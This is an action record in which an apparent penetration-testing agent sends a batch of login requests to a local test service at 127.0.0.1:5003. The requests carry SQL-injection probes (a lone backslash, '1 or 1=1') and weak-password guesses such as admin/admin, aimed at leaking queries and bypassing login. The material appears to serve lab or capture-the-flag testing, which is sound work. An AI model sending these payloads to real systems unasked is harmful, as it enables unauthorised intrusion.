# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"反斜杠若拼接进 SQL 会抛异常并泄露查询语句","identifier":"leak_sql_backslash","params":{"form":{"password":"\\","role":"employee","username":"emp"},"headers":{"X-Requested-With":"XMLHttpRequest"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/login"},"reason":"用反斜杠触发 SQL 异常泄露源码","tool_name":"do_http_request"},{"expectations":"若 role 与用户存储角色匹配则登录成功","identifier":"login_role_emp","params":{"form":{"password":"emppassword","role":"emp","username":"emp"},"headers":{"X-Requested-With":"XMLHttpRequest"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/login"},"reason":"测试 role=emp 变体","tool_name":"do_http_request"},{"expectations":"弱口令 admin 登录是否成功","identifier":"login_admin_guess1","params":{"form":{"password":"admin","role":"admin","username":"admin"},"headers":{"X-Requested-With":"XMLHttpRequest"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/login"},"reason":"尝试 admin/admin 弱口令","tool_name":"do_http_request"},{"expectations":"弱口令 admin 登录是否成功","identifier":"login_admin_guess2","params":{"form":{"password":"password","role":"admin","username":"admin"},"headers":{"X-Requested-With":"XMLHttpRequest"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/login"},"reason":"尝试 admin/password 弱口令","tool_name":"do_http_request"},{"expectations":"返回 Invalid input 说明空格/等号被过滤","identifier":"filter_oracle_space","params":{"form":{"password":"x","role":"employee","username":"1 or 1=1"},"headers":{"X-Requested-With":"XMLHttpRequest"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:5003/login"},"reason":"探测 is_safe_input 过滤字符集","tool_name":"do_http_request"}],"identifier":"leak_sql_and_login_variants"}
```

